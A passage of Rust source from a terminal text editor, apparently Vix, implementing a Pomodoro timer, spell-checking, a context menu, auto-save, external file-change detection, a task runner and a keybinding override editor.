    pub fn pomodoro_running(&self) -> bool {
        self.pomodoro
            .as_ref()
            .is_some_and(crate::pomodoro_tool::Timer::is_running)
    }

    /// Advance a running Pomodoro countdown by the real time elapsed since the
    /// last tick, performing phase transitions. Called once per event-loop pass.
    pub fn poll_pomodoro(&mut self) {
        use crate::pomodoro_tool::Tick;
        let Some(timer) = self.pomodoro.as_mut().filter(|t| t.is_running()) else {
            self.pomodoro_last_tick = None;
            return;
        };
        let now = std::time::Instant::now();
        let last = *self.pomodoro_last_tick.get_or_insert(now);
        let secs = now.duration_since(last).as_secs();
        if secs == 0 {
            return;
        }
        // Keep the fractional remainder so the countdown stays accurate over time.
        self.pomodoro_last_tick = Some(later(last, std::time::Duration::from_secs(secs)));
        match timer.tick(secs) {
            Tick::BreakStarted => {
                // Same text as `ui.pomodoro_break_label` (Run H, T524:
                // was a separate, identical-in-every-locale duplicate
                // key, despite living in a different namespace file).
                self.status = t!("ui.pomodoro_break_label").to_string();
                self.visible.set(Visible::POMODORO, true); // surface the break alert
            }
            Tick::Finished => {
                self.status = t!("status.pomodoro_done").to_string();
                self.pomodoro = None;
                self.visible.set(Visible::POMODORO, false);
            }
            Tick::None => {}
        }
    }

    /// Handle a key for the Pomodoro dialog. While idle, ↑/↓ adjust the work
    /// length and Enter starts (closing the dialog); while running, Enter stops;
    /// during the break, Enter cancels. Esc closes the dialog (cancelling a run).
    fn pomodoro_key(&mut self, key: KeyEvent) {
        use crate::pomodoro_tool::Phase;
        match key.code {
            KeyCode::Up | KeyCode::Right | KeyCode::Down | KeyCode::Left => {
                let step = if matches!(key.code, KeyCode::Up | KeyCode::Right) {
                    1
                } else {
                    -1
                };
                let refused = self
                    .pomodoro
                    .as_mut()
                    .and_then(|t| t.adjust_minutes(step).err());
                if let Some(e) = refused {
                    self.messages
                        .error(t!("msg.command_failed", error = e.to_string()).to_string());
                }
            }
            KeyCode::Enter | KeyCode::Char(' ') => self.pomodoro_primary(),
            KeyCode::Esc => {
                // Cancel a running work/break and drop the timer, then hide.
                if let Some(t) = self.pomodoro.as_mut() {
                    t.stop();
                }
                if matches!(
                    self.pomodoro.as_ref().map(|t| t.phase),
                    Some(Phase::Idle) | None
                ) {
                    self.pomodoro = None;
                }
                self.visible.set(Visible::POMODORO, false);
            }
            _ => {}
        }
    }

    // ----- merge conflicts ------------------------------------------------

    /// Toggle spell-checking (red underline in comments/strings), persisting the
    /// choice and refreshing the marks on the active buffer.
    fn toggle_spellcheck(&mut self) {
        self.flags.toggle(AppFlags::SPELLCHECK);
        let on = self.flags.contains(AppFlags::SPELLCHECK);
        self.settings.typing.spellcheck = on;
        if !on {
            self.speller = None;
            self.speller_locale = None;
            if let Some(t) = self.editor.active_tab_mut() {
                t.editor.clear_spell_marks();
            }
        }
        self.refresh_spellcheck();
        self.status = if on {
            t!("status.spellcheck_on")
        } else {
            t!("status.spellcheck_off")
        }
        .to_string();
    }

    /// Load the spell checker for the active UI locale if needed (enabled, and not
    /// already loaded for that locale). A missing dictionary leaves the checker
    /// unset, so spell-checking is silently inert until the locale changes.
    fn ensure_speller(&mut self) {
        if !self.flags.contains(AppFlags::SPELLCHECK) {
            return;
        }
        let locale = rust_i18n::locale().to_string();
        if self.speller_locale.as_deref() == Some(locale.as_str()) {
            return;
        }
        match crate::spellcheck::load_for(&self.settings.dictionary_path, &locale) {
            Ok(mut sc) => {
                for word in Self::load_user_words() {
                    sc.add_word(&word);
                }
                self.speller = Some(sc);
                self.speller_error = None;
            }
            Err(e) => {
                self.speller = None;
                self.speller_error = Some(e.to_string());
            }
        }
        self.speller_locale = Some(locale);
    }

    /// Read the persisted personal word list (one word per line). Empty when the
    /// file is missing or unreadable.
    fn load_user_words() -> Vec<String> {
        let Some(path) = Settings::user_dictionary_path() else {
            return Vec::new();
        };
        let Ok(text) = std::fs::read_to_string(path) else {
            return Vec::new();
        };
        text.lines()
            .map(str::trim)
            .filter(|l| !l.is_empty())
            .map(str::to_string)
            .collect()
    }

    /// Append `word` to the persisted personal word list, creating it if needed
    /// and skipping duplicates.
    fn persist_user_word(word: &str) {
        use std::io::Write;
        let Some(path) = Settings::user_dictionary_path() else {
            return;
        };
        if Self::load_user_words().iter().any(|w| w == word) {
            return;
        }
        if let Some(dir) = path.parent() {
            let _ = std::fs::create_dir_all(dir);
        }
        if let Ok(mut f) = std::fs::OpenOptions::new()
            .create(true)
            .append(true)
            .open(&path)
        {
            // One write for the whole line: `writeln!` writes the newline
            // separately, so two writers could share a line (T973).
            let _ = f.write_all(format!("{word}\n").as_bytes());
        }
    }

    /// `(active tab, revision)` of the active text tab, for cheap change
    /// detection; `None` when there is no text tab (none open, or an image).
    fn active_revision_key(&self) -> Option<(usize, u64)> {
        self.editor
            .active_tab()
            .filter(|t| !t.is_image())
            .map(|t| (self.editor.active, t.editor.revision()))
    }

    /// [`Self::refresh_spellcheck`] for the per-frame call in `ui::draw`: does
    /// nothing unless the active tab or its content changed since the last
    /// refresh (T597). Anything else that changes the answer (toggling
    /// spell-check, accepting a suggestion, adding or ignoring a word) calls
    /// `refresh_spellcheck` directly, which always recomputes.
    pub fn refresh_spellcheck_if_stale(&mut self) {
        if self.spell_key == self.active_revision_key() {
            return;
        }
        self.refresh_spellcheck();
    }

    /// Recompute the misspelled-word underlines on the active buffer. Scans only
    /// comment and string ranges; clears the marks when spell-checking is off, no
    /// dictionary loaded, or the tab is not editable text.
    pub fn refresh_spellcheck(&mut self) {
        self.spell_key = self.active_revision_key();
        self.ensure_speller();
        let Some(sc) = self.speller.as_ref() else {
            if let Some(t) = self.editor.active_tab_mut() {
                t.editor.clear_spell_marks();
            }
            return;
        };
        // 1. Gather (base char offset, text) for each comment/string range.
        let Some(t) = self.editor.active_tab_mut() else {
            return;
        };
        if t.is_image() {
            t.editor.clear_spell_marks();
            return;
        }
        let chunks: Vec<(usize, String)> = t
            .editor
            .comment_string_ranges()
            .into_iter()
            .map(|(s, e)| (s, t.editor.char_text(s, e)))
            .collect();
        // 2. Compute misspelled spans with the checker (disjoint from `self.editor`).
        let mut spans = Vec::new();
        for (base, text) in &chunks {
            spans.extend(sc.misspellings_in(text, *base));
        }
        // 3. Apply the underline marks.
        t.editor.set_spell_marks(spans);
    }

    /// Open the spell-suggestion popup (Ctrl+;) for the misspelled word at the
    /// cursor. Reports a status when spell-checking is off/unavailable, the cursor
    /// is not on a word, or that word is spelled correctly.
    fn open_spell_suggest(&mut self) {
        if self.flags.contains(AppFlags::SPELLCHECK) {
            self.ensure_speller();
        }
        let Some(sc) = self.speller.as_ref() else {
            self.status = match self.speller_error.as_deref() {
                // Spell-checking is on, but loading genuinely failed: say why
                // (permission error / corrupt dictionary / no dictionary for
                // this locale) instead of the generic "check the directory"
                // advice, which is only actually actionable for that last case.
                Some(detail) => t!("status.spell_load_failed", error = detail).to_string(),
                None => t!("status.spell_unavailable").into(),
            };
            return;
        };
        let found = self.editor.active_tab().and_then(|t| {
            if t.is_image() {
                return None;
            }
            t.editor.word_at(t.editor.get_cursor())
        });
        let Some((start, end, word)) = found else {
            self.status = t!("status.spell_no_word").into();
            return;
        };
        if sc.check(&word) {
            self.status = t!("status.spell_ok").into();
            return;
        }
        let suggestions = sc.suggest(&word);
        self.spell_suggest = Some(SpellSuggest {
            word,
            span: (start, end),
            suggestions,
            selected: 0,
        });
    }

    /// Handle a key in the spelling-suggestion popup: Up/Down move, Enter replaces the word,
    /// `a` adds it to the dictionary, `i` ignores it for the session, Esc closes.
    fn spell_suggest_key(&mut self, key: KeyEvent) {
        match key.code {
            KeyCode::Up => {
                if let Some(p) = self.spell_suggest.as_mut() {
                    p.selected = p.selected.minus(1);
                }
            }
            KeyCode::Down => {
                if let Some(p) = self.spell_suggest.as_mut()
                    && p.selected.plus(1) < p.suggestions.len()
                {
                    p.selected = p.selected.plus(1);
                }
            }
            KeyCode::Enter => self.spell_apply_selected(),
            KeyCode::Char('a' | 'A') => self.spell_add_word(),
            KeyCode::Char('i' | 'I') => self.spell_ignore_word(),
            KeyCode::Esc => self.spell_suggest = None,
            _ => {}
        }
    }

    /// Handle a mouse event in the spelling popup: a left click on a suggestion applies it.
    fn spell_suggest_mouse(&mut self, mouse: MouseEvent) {
        let r = self.layout.spell_suggest;
        let Some(row) = crate::app::hit::left_click_row(r, mouse) else {
            return;
        };
        if let Some(p) = self.spell_suggest.as_mut()
            && row < p.suggestions.len()
        {
            p.selected = row;
            self.spell_apply_selected();
        }
    }

    /// Replace the misspelled word with the highlighted suggestion.
    fn spell_apply_selected(&mut self) {
        let Some(p) = self.spell_suggest.take() else {
            return;
        };
        let Some(rep) = p.suggestions.get(p.selected).cloned() else {
            return;
        };
        if let Some(t) = self.editor.active_tab_mut() {
            replace_char_span(t, p.span, &rep);
            t.dirty = true;
            t.preview = false;
        }
        self.refresh_spellcheck();
    }

    /// Add the misspelled word to the user dictionary, persisting it across
    /// sessions in `user_dictionary.txt`.
    fn spell_add_word(&mut self) {
        let Some(p) = self.spell_suggest.take() else {
            return;
        };
        if let Some(sc) = self.speller.as_mut() {
            sc.add_word(&p.word);
        }
        Self::persist_user_word(&p.word);
        self.status = t!("status.spell_added", word = p.word).to_string();
        self.refresh_spellcheck();
    }

    /// Ignore the misspelled word for the rest of the session.
    fn spell_ignore_word(&mut self) {
        let Some(p) = self.spell_suggest.take() else {
            return;
        };
        if let Some(sc) = self.speller.as_mut() {
            sc.ignore_word(&p.word);
        }
        self.status = t!("status.spell_ignored", word = p.word).to_string();
        self.refresh_spellcheck();
    }

    // ----- right-click context menu ---------------------------------------

    /// Open the editor context menu at screen position `(x, y)`.
    fn open_context_menu(&mut self, x: u16, y: u16) {
        let selected = CONTEXT_ITEMS
            .iter()
            .position(|(_, a)| *a != SEP_ACTION)
            .unwrap_or(0);
        self.context_menu = Some(ContextMenu { selected, x, y });
    }

    /// Handle a key in the right-click context menu: Up/Down skip separator rows, Enter runs
    /// the item, Esc closes.
    fn context_menu_key(&mut self, key: KeyEvent) {
        match key.code {
            KeyCode::Up => self.context_move(false),
            KeyCode::Down => self.context_move(true),
            KeyCode::Enter => self.run_context_selected(),
            KeyCode::Esc => self.context_menu = None,
            _ => {}
        }
    }

    /// Move the context-menu selection to the next/previous non-separator row.
    fn context_move(&mut self, down: bool) {
        let Some(cm) = self.context_menu.as_mut() else {
            return;
        };
        let n = CONTEXT_ITEMS.len();
        let mut i = cm.selected;
        for _ in 0..n {
            i = if down {
                vix_list_state::wrap_down(i, n)
            } else {
                vix_list_state::wrap_up(i, n)
            };
            if CONTEXT_ITEMS
                .get(i)
                .is_some_and(|item| item.1 != SEP_ACTION)
            {
                break;
            }
        }
        cm.selected = i;
    }

    /// Handle a mouse event in the context menu: a click outside dismisses it, a click on an
    /// item runs it (separators are inert).
    fn context_menu_mouse(&mut self, mouse: MouseEvent) {
        if !matches!(mouse.kind, MouseEventKind::Down(MouseButton::Left)) {
            return;
        }
        let r = self.layout.context_menu;
        if !rect_contains(r, mouse.column, mouse.row) {
            self.context_menu = None; // click outside dismisses
            return;
        }
        let row = usize::from(mouse.row.minus(r.y.plus(1))); // +1 for the top border
        if CONTEXT_ITEMS
            .get(row)
            .is_some_and(|item| item.1 != SEP_ACTION)
        {
            if let Some(cm) = self.context_menu.as_mut() {
                cm.selected = row;
            }
            self.run_context_selected();
        }
    }

    /// Run the highlighted context-menu action and close the menu.
    fn run_context_selected(&mut self) {
        let action = self
            .context_menu
            .as_ref()
            .and_then(|cm| CONTEXT_ITEMS.get(cm.selected).map(|item| item.1));
        self.context_menu = None;
        if let Some(action) = action
            && action != SEP_ACTION
        {
            self.run_action(action);
        }
    }

    // ----- git changes panel ----------------------------------------------

    // ----- Debugger (DAP) -------------------------------------------------

    /// Whether a debug session is active (drives the fast poll cadence).
    #[must_use]
    pub fn dap_busy(&self) -> bool {
        self.dap.busy()
    }

    /// Install any completed background reparse (large-file async highlighting).
    pub fn poll_parse(&mut self) {
        self.editor.poll_parse();
    }

    /// Periodically save the active dirty, file-backed buffer when auto-save is
    /// enabled (every few seconds). Uses a plain write (no format-on-save churn).
    pub fn poll_auto_save(&mut self) {
        if self.settings.editor_behavior.auto_save != crate::settings::AutoSave::Interval {
            return;
        }
        if self
            .last_auto_save
            .is_some_and(|t| t.elapsed() < std::time::Duration::from_secs(5))
        {
            return;
        }
        self.last_auto_save = Some(std::time::Instant::now());
        let savable = self
            .editor
            .active_tab()
            .is_some_and(|t| t.dirty && t.path.is_some() && t.image.is_none() && !t.is_remote());
        if savable && self.write_active_to_disk_automatically() {
            self.status = t!("status.auto_saved").to_string();
        }
    }

    /// [`App::write_active_to_disk`] for a save the user did not ask for: the
    /// line being typed keeps its trailing blanks (T966).
    pub(super) fn write_active_to_disk_automatically(&mut self) -> bool {
        self.editor
            .flags
            .insert(crate::editor::Flags::AUTOMATIC_SAVE);
        let written = self.write_active_to_disk();
        self.editor
            .flags
            .remove(crate::editor::Flags::AUTOMATIC_SAVE);
        written
    }

    /// When "Highlight Word" is on, mark the occurrences of the identifier
    /// under the cursor on and around the visible rows of the active buffer
    /// (recomputed only when the buffer, cursor or viewport changes). Clears
    /// the marks when the cursor is not on a word.
    pub fn refresh_word_highlight(&mut self) {
        if !self.settings.editor_visual.highlight_word {
            return;
        }
        let rows = usize::from(self.layout.editor.height);
        let key = self.editor.active_tab().filter(|t| !t.is_image()).map(|t| {
            (
                self.editor.active,
                t.editor.revision(),
                t.editor.get_cursor(),
                t.editor.top_line(),
                rows,
            )
        });
        if key == self.word_highlight_key {
            return;
        }
        self.word_highlight_key = key;
        let Some(word) = self.symbol_under_cursor() else {
            self.editor.set_word_marks(Vec::new());
            return;
        };
        let Some(tab) = self.editor.active_tab() else {
            return;
        };
        // Whole-word occurrences of `word` on screen first, then outward
        // from it, capped and bounded to keep the pass cheap, searched over
        // the rope's chunks without copying the buffer (T851, T852).
        let rope = tab.editor.code_ref().rope();
        let top = tab.editor.top_line();
        let cursor_line = rope.char_to_line(tab.editor.get_cursor().min(rope.len_chars()));
        let marks = word_marks_near(rope, &word, top..top.plus(rows), cursor_line);
        // A single occurrence (the word itself) isn't worth highlighting.
        self.editor
            .set_word_marks(if marks.len() > 1 { marks } else { Vec::new() });
    }

    /// Detect files changed on disk by another process (a formatter, `git`, a
    /// second editor) and react: clean buffers are reloaded; a buffer with unsaved
    /// edits gets a one-time warning. Throttled to once per second.
    pub fn poll_file_changes(&mut self) {
        if self
            .last_disk_poll
            .is_some_and(|t| t.elapsed() < std::time::Duration::from_secs(1))
        {
            return;
        }
        self.last_disk_poll = Some(std::time::Instant::now());
        self.check_file_changes();
    }

    /// [`App::poll_file_changes`] without its once-a-second throttle: stat
    /// every open file now and react to the ones that changed. For a driver
    /// that changes files itself and wants the reaction at once and the same
    /// every run (the chaos monkey's `--churn`, T831).
    pub fn check_file_changes(&mut self) {
        // Drop the state of files whose tabs closed since the last poll (T830).
        self.prune_closed_file_state();
        // Nothing to poll over a lost connection (each try would wait for
        // `ssh`'s connect timeout); Reconnect resumes it (T713).
        if self.remote_connection_lost() {
            return;
        }

        let mut reload_clean = false;
        let mut dirty_changed: Vec<PathBuf> = Vec::new();
        let mut changed_on_disk: Vec<PathBuf> = Vec::new();
        let mut lost = None;
        let auth = crate::authority::current();
        // One batch for every open file: a single round trip under a remote
        // authority (T717), the same per-file stats locally.
        let watched: Vec<(&PathBuf, bool)> = self
            .editor
            .tabs
            .iter()
            .filter(|tab| tab.image.is_none() && !tab.is_pdf())
            .filter_map(|tab| tab.path.as_ref().map(|p| (p, tab.dirty)))
            .collect();
        let paths: Vec<&std::path::Path> = watched.iter().map(|(p, _)| p.as_path()).collect();
        let stats = auth.metadata_batch(&paths);
        for ((path, dirty), stat) in watched.iter().zip(stats) {
            let stat = match stat {
                Ok(stat) => stat,
                Err(e) if e.kind() == std::io::ErrorKind::NotConnected => {
                    lost = Some(e);
                    break;
                }
                Err(_) => continue,
            };
            let Some(mtime) = stat.modified else {
                continue;
            };
            let previous = self.disk_mtimes.insert((*path).clone(), mtime);
            // Only act on a *change* (the first sighting just records the mtime).
            if previous.is_some_and(|p| p != mtime) {
                changed_on_disk.push((*path).clone());
                if *dirty {
                    dirty_changed.push((*path).clone());
                } else {
                    reload_clean = true;
                }
            }
        }
        if let Some(e) = lost
            && self.note_remote_error(&e)
        {
            return;
        }
        // T623: servers that registered watchers hear about outside edits.
        self.forward_watched_files(changed_on_disk);
        if reload_clean {
            let n = self.reload_clean_buffers();
            if n > 0 {
                self.status = t!("status.reloaded_external", count = n).to_string();
            }
        }
        for path in dirty_changed {
            self.messages
                .warn(t!("msg.external_change_unsaved", path = path.display()).to_string());
        }
    }

    /// Whether a background reparse is in flight (keeps the event loop ticking
    /// fast so the new highlights appear promptly).
    #[must_use]
    pub fn parse_busy(&self) -> bool {
        self.editor.parse_pending()
    }

    /// Drain debug-adapter events and apply them. Called each event-loop iteration.
    pub fn poll_dap(&mut self) {
        if !self.dap.is_active() {
            return;
        }
        for event in self.dap.poll() {
            self.apply_dap_event(event);
            self.request_frame();
        }
    }

    // ----- git branch switcher --------------------------------------------

    // ----- Tasks (tasks.toml runner) --------------------------------------

    /// Open the task chooser from the workspace's `tasks.toml`, or report when no
    /// tasks are defined.
    fn open_tasks(&mut self) {
        let tasks = crate::tasks::task::from_vix_tasks(&crate::tasks::load(&self.root));
        if tasks.is_empty() {
            self.status = t!("status.no_tasks").to_string();
            return;
        }
        self.chooser.open_task(TaskChooser { tasks, selected: 0 });
    }

    /// Handle a key in the task chooser: Up/Down move (wrapping), Enter runs the task, Esc
    /// closes.
    fn tasks_key(&mut self, key: KeyEvent) {
        match key.code {
            KeyCode::Up => {
                if let Some(c) = self.chooser.task_mut() {
                    let n = c.tasks.len();
                    c.selected = vix_list_state::wrap_up(c.selected, n);
                }
            }
            KeyCode::Down => {
                if let Some(c) = self.chooser.task_mut() {
                    c.selected = vix_list_state::wrap_down(c.selected, c.tasks.len());
                }
            }
            KeyCode::Enter => self.run_selected_task(),
            KeyCode::Esc => self.chooser = None,
            _ => {}
        }
    }

    /// Handle a mouse event in the task chooser: clicking a row runs that task.
    fn tasks_mouse(&mut self, mouse: MouseEvent) {
        if let Some(idx) = self.chooser_row(mouse)
            && let Some(c) = self.chooser.task_mut()
            && idx < c.tasks.len()
        {
            c.selected = idx;
            self.run_selected_task();
        }
    }

    /// Run the highlighted task's command through the async Run pipeline.
    /// Also records it in the project `run` slot's history and as the most
    /// recent project command of any kind (`project.repeat_last_task`),
    /// whichever chooser it came from (Tools → Tasks… or Project → Run
    /// Task…) — one code path, so the two never drift.
    fn run_selected_task(&mut self) {
        let Some(c) = self.chooser.take_task() else {
            return;
        };
        if let Some(task) = c.tasks.get(c.selected) {
            let command = task.command.clone();
            self.set_next_matcher(&task.name, task.matcher.as_deref());
            let matcher = self.pending_matcher.clone();
            self.run_command(&command);
            self.ensure_project_session_loaded();
            crate::tasks::history::push_history(
                &mut self.project_history.run,
                command.clone(),
                crate::tasks::history::DuplicatePolicy::IgnoreConsecutive,
            );
            let root = self.root.clone();
            self.remember_last_project_run(command, &root, matcher);
        }
    }

    // ----- Scripting (vix-script wiring) ------------------------------------
    //
    // `vix-script` provides the pure engine (Rhai compile/invoke, resource
    // limits, discovery); everything host-side — reading the real
    // buffer/selection/cursor into a `HostState` snapshot before a call and
    // applying its effects after, the palette/menu/prompt/message
    // integration, and error routing — lives here
    // (`crates/vix-script/spec/index.md`, improvement plan T103). Key
    // bindings a script requested via `bind_key` are loaded (`LoadedScript::
    // bindings`) but not yet wired to real key dispatch — that's T104.

    // ----- script trust (T132) ---------------------------------------------
    //
    // vix-script auto-loads and runs every `.rhai` file under a workspace's
    // `.vix/scripts/` at startup with no confirmation today — sandboxed (no
    // file/network access, § crates/vix-script/spec/index.md), but still
    // able to read/rewrite the open buffer, spam messages, or plant a fake
    // `prompt()` on first open. Cloning an untrusted repo and opening it in
    // Vix would otherwise run its scripts silently. Global scripts
    // (`Settings::scripts_dir()`) need no such gate — the user put them
    // there directly, not some repo's own author.

    /// Resolve every current override request — persisted
    /// (`keybindings.toml`) and every currently-loaded script's
    /// `bind_key` requests (T104j) — against the active keymap's
    /// built-ins and against each other, in one combined batch, via
    /// `apply_key_overrides`. Combining both sources into a single call
    /// matters: the "a token claimed twice is a conflict, regardless of
    /// source" rule (§ `crates/vix-keybindings/spec/index.md` "Conflict
    /// handling") only holds if a persisted override and a script's
    /// override are resolved together, not in two separate calls that
    /// would each see the other's token as simply unclaimed. A script
    /// binding's `command_id` isn't yet a dispatchable action id on its
    /// own — it becomes one the same way the command palette's
    /// `script:`-prefixed entries do, `format!("script:{stem}:{command_id}")`
    /// (`App::run_script_command` already parses exactly that shape).
    /// Called at startup, and by `script.reload`/`keybindings.reload`.
    pub fn resolve_key_overrides(&mut self) {
        let mut requests: Vec<vix_keybindings::Override> = Settings::keybindings_path()
            .map_or_default(|path| vix_keybindings::user_bindings::load(&path))
            .into_iter()
            .map(|b| vix_keybindings::Override {
                key_token: b.key_token,
                action_id: b.action_id,
                source: vix_keybindings::Source::User,
            })
            .collect();
        requests.extend(self.script_key_requests());
        self.apply_key_overrides(requests);
    }

    /// Resolve `requests` against the active keymap's built-ins (T104i),
    /// replacing `self.key_overrides` with the winners. Split out from
    /// `resolve_key_overrides` so tests can drive the choke point
    /// directly with hand-built requests, without touching the real
    /// `keybindings.toml` path or a real loaded script. A token two or
    /// more requests claim is rejected outright (all of them dropped)
    /// and reported as an error naming every source; a request that wins
    /// but also claims a token a built-in already owns is reported once,
    /// informationally — it still wins, the built-in just won't fire for
    /// that key any more.
    pub fn apply_key_overrides(&mut self, requests: Vec<vix_keybindings::Override>) {
        let resolved = vix_keybindings::resolve(requests, &self.settings.keymap);
        for conflict in &resolved.conflicts {
            let sources = conflict
                .sources
                .iter()
                .map(vix_keybindings::Source::describe)
                .collect::<Vec<_>>()
                .join(", ");
            self.messages.error(
                t!(
                    "msg.keybinding_conflict",
                    token = conflict.key_token.clone(),
                    sources = sources
                )
                .to_string(),
            );
        }
        for shadow in &resolved.shadows {
            self.messages.info(
                t!(
                    "msg.keybinding_shadows_builtin",
                    token = shadow.key_token.clone(),
                    action = shadow.shadowed_action_id
                )
                .to_string(),
            );
        }
        self.key_overrides = resolved
            .accepted
            .into_iter()
            .map(|o| (o.key_token, o.action_id))
            .collect();
    }

    /// `keybindings.reload`: re-run `resolve_key_overrides` and report
    /// how many ended up active, so a hand-edited `keybindings.toml` can
    /// be picked up without restarting — mirrors `script.reload`'s shape.
    fn reload_key_overrides(&mut self) {
        self.resolve_key_overrides();
        self.messages
            .info(t!("msg.keybindings_reloaded", count = self.key_overrides.len()).to_string());
    }

    // ----- keybinding editor (Vix → Keybindings…, T204) -------------------

    /// `keybindings.editor`: open the editable keybinding overlay over the
    /// active keymap's current bindings.
    fn open_keybinding_editor(&mut self) {
        self.keybinding_editor = Some(vix_keybinding_editor_panel::Panel::open(
            self.build_keybinding_rows(),
        ));
    }

    /// Assemble every rebindable row: the active keymap's *top-level*
    /// bindings (chorded contexts are excluded — overrides never resolve
    /// against them, see `crates/vix-keybinding-editor-panel/spec/index.md`
    /// "Contents"), the keymap-agnostic [`vix_keybindings::SHARED`]
    /// bindings, and any token already accepted into
    /// [`App::key_overrides`] (covers a user/script token bound to a key
    /// with no built-in at all). Each token's `Source` is `User` when
    /// `keybindings.toml` names it, `Script` when a loaded script's
    /// `bindings` do, else `BuiltIn`.
    fn build_keybinding_rows(&self) -> Vec<vix_keybinding_editor_panel::Row> {
        use vix_keybinding_editor_panel::{Row, Source};
        let user_overrides = Settings::keybindings_path()
            .map_or_default(|path| vix_keybindings::user_bindings::load(&path));
        let overridden_tokens: std::collections::HashSet<&str> = user_overrides
            .iter()
            .map(|b| b.key_token.as_str())
            .collect();

        let mut tokens: std::collections::BTreeSet<String> = std::collections::BTreeSet::new();
        for table in vix_keybindings::TABLES
            .iter()
            .filter(|t| t.keymap_id == self.settings.keymap)
        {
            for ctx in table.contexts.iter().filter(|c| c.name.is_empty()) {
                for b in ctx.bindings {
                    tokens.insert(b.key_token.to_string());
                }
            }
        }
        for b in vix_keybindings::SHARED {
            tokens.insert(b.key_token.to_string());
        }
        tokens.extend(self.key_overrides.keys().cloned());

        tokens
            .into_iter()
            .filter_map(|key_token| {
                let action_id = self
                    .key_overrides
                    .get(&key_token)
                    .cloned()
                    .or_else(|| {
                        vix_keybindings::lookup(&self.settings.keymap, "", &key_token)
                            .map(str::to_string)
                    })
                    .or_else(|| vix_keybindings::lookup_shared(&key_token).map(str::to_string))?;
                let source = if overridden_tokens.contains(key_token.as_str()) {
                    Source::User
                } else if let Some(stem) = self.script_binding_stem(&key_token) {
                    Source::Script(stem)
                } else {
                    Source::BuiltIn
                };
                Some(Row {
                    key_display: modifier_token_display(&key_token),
                    key_token,
                    action_title: Self::action_title(&action_id),
                    action_id,
                    source,
                })
            })
            .collect()
    }

    /// Rebuild the open keybinding editor's rows in place after a rebind or
    /// a reset, keeping the query/sort/scroll and clamping the selection if
    /// the row count shrank.
    fn refresh_keybinding_editor(&mut self) {
        let rows = self.build_keybinding_rows();
        if let Some(p) = self.keybinding_editor.as_mut() {
            p.rows = rows;
            let len = p.len();
            if p.selected >= len {
                p.selected = len.minus(1);
            }
        }
    }

    /// Key handling for the keybinding editor overlay: mirrors the F1
    /// keyboard-shortcut panel's filter/scroll keys, plus Enter to rebind
    /// and Delete to reset the selected row.
    fn keybinding_editor_key(&mut self, key: KeyEvent) {
        if self.keybinding_editor.is_none() {
            return;
        }
        let page = (usize::from(self.layout.keybinding_editor_body.height)).max(1);
        match key.code {
            KeyCode::Esc => {
                self.keybinding_editor = None;
                return;
            }
            KeyCode::Enter => {
                self.begin_rebind_selected_keybinding();
                return;
            }
            KeyCode::Delete => {
                self.reset_selected_keybinding();
                return;
            }
            _ => {}
        }
        let Some(p) = self.keybinding_editor.as_mut() else {
            return;
        };
        match key.code {
            KeyCode::Backspace => p.backspace(),
            KeyCode::Up => p.select_up(1),
            KeyCode::Down => p.select_down(1),
            KeyCode::PageUp => p.select_up(page),
            KeyCode::PageDown => p.select_down(page),
            KeyCode::Char(c) if !Self::ctrl(&key) && !Self::alt(&key) => p.push(c),
            _ => {}
        }
    }

    /// Mouse handling for the keybinding editor overlay: the wheel scrolls
    /// the selection; a click on a column header sorts by it.
    fn keybinding_editor_mouse(&mut self, mouse: MouseEvent) {
        use vix_keybinding_editor_panel::Column;
        match mouse.kind {
            MouseEventKind::ScrollUp => {
                if let Some(p) = self.keybinding_editor.as_mut() {
                    p.select_up(3);
                }
            }
            MouseEventKind::ScrollDown => {
                if let Some(p) = self.keybinding_editor.as_mut() {
                    p.select_down(3);
                }
            }
            MouseEventKind::Down(MouseButton::Left) => {
                let headers = self.layout.keybinding_editor_headers;
                let col = if rect_contains(headers[0], mouse.column, mouse.row) {
                    Some(Column::Action)
                } else if rect_contains(headers[1], mouse.column, mouse.row) {
                    Some(Column::Keys)
                } else {
                    None
                };
                if let (Some(col), Some(p)) = (col, self.keybinding_editor.as_mut()) {
                    p.toggle_sort(col);
                }
            }
            _ => {}
        }
    }

    /// Enter (or a click, T204 roadmap) on the selected row: stash its
    /// action id and open a prompt for the replacement key, typed as a
    /// `vix-macros` token — see [`App::accept_rebind_key`].
    fn begin_rebind_selected_keybinding(&mut self) {
        let Some((action_id, action_title)) = self
            .keybinding_editor
            .as_ref()
            .and_then(vix_keybinding_editor_panel::Panel::selected_row)
            .map(|r| (r.action_id.clone(), r.action_title.clone()))
        else {
            return;
        };
        self.pending_rebind_action_id = Some(action_id);
        self.prompt = Some(Prompt::new(
            PromptKind::RebindKey,
            t!("prompt.rebind_key", action = action_title).to_string(),
        ));
    }

    /// `PromptKind::RebindKey`'s accept handler: validate the typed token
    /// via `vix_macros::decode_key` (rejecting anything it can't parse),
    /// then re-encode the decoded key through `vix_macros::encode_key` so
    /// the persisted token is always in canonical form regardless of how
    /// it was typed. Persists via `vix_keybindings::user_bindings::upsert`
    /// and re-resolves — a rebind that collides with another override is
    /// reported the same way `keybindings.reload` reports any conflict,
    /// not specially here.
    fn accept_rebind_key(&mut self, input: &str) {
        self.accept_rebind_key_at(input, Settings::keybindings_path().as_deref());
    }

    /// Testable core of [`Self::accept_rebind_key`] with an explicit bindings path.
    fn accept_rebind_key_at(&mut self, input: &str, path: Option<&Path>) {
        let Some(action_id) = self.pending_rebind_action_id.take() else {
            return;
        };
        if input.is_empty() {
            return;
        }
        let Some(key_event) = vix_macros::decode_key(input) else {
            self.messages
                .error(t!("msg.rebind_invalid_token", token = input.to_string()).to_string());
            return;
        };
        let key_token = vix_macros::encode_key(key_event);
        let Some(path) = path else {
            return;
        };
        if let Err(e) = vix_keybindings::user_bindings::upsert(
            path,
            vix_keybindings::UserBinding {
                key_token: key_token.clone(),
                action_id,
            },
        ) {
            self.messages
                .error(t!("msg.keybinding_save_failed", error = e.to_string()).to_string());
            return;
        }
        self.resolve_key_overrides();
        self.refresh_keybinding_editor();
        self.messages
            .info(t!("msg.keybinding_rebound", token = key_token).to_string());
    }

    /// Delete on the selected row: only acts when it's resettable (a user
    /// override — `Row::resettable`), removing it from `keybindings.toml`
    /// and re-resolving so the built-in (or script) binding takes back
    /// over.
    fn reset_selected_keybinding(&mut self) {
        self.reset_selected_keybinding_at(Settings::keybindings_path().as_deref());
    }

    /// Testable core of [`Self::reset_selected_keybinding`] with an explicit bindings path.
    fn reset_selected_keybinding_at(&mut self, path: Option<&Path>) {
        let Some(key_token) = self
            .keybinding_editor
            .as_ref()
            .and_then(vix_keybinding_editor_panel::Panel::selected_row)
            .filter(|r| r.resettable())
            .map(|r| r.key_token.clone())
        else {
            return;
        };
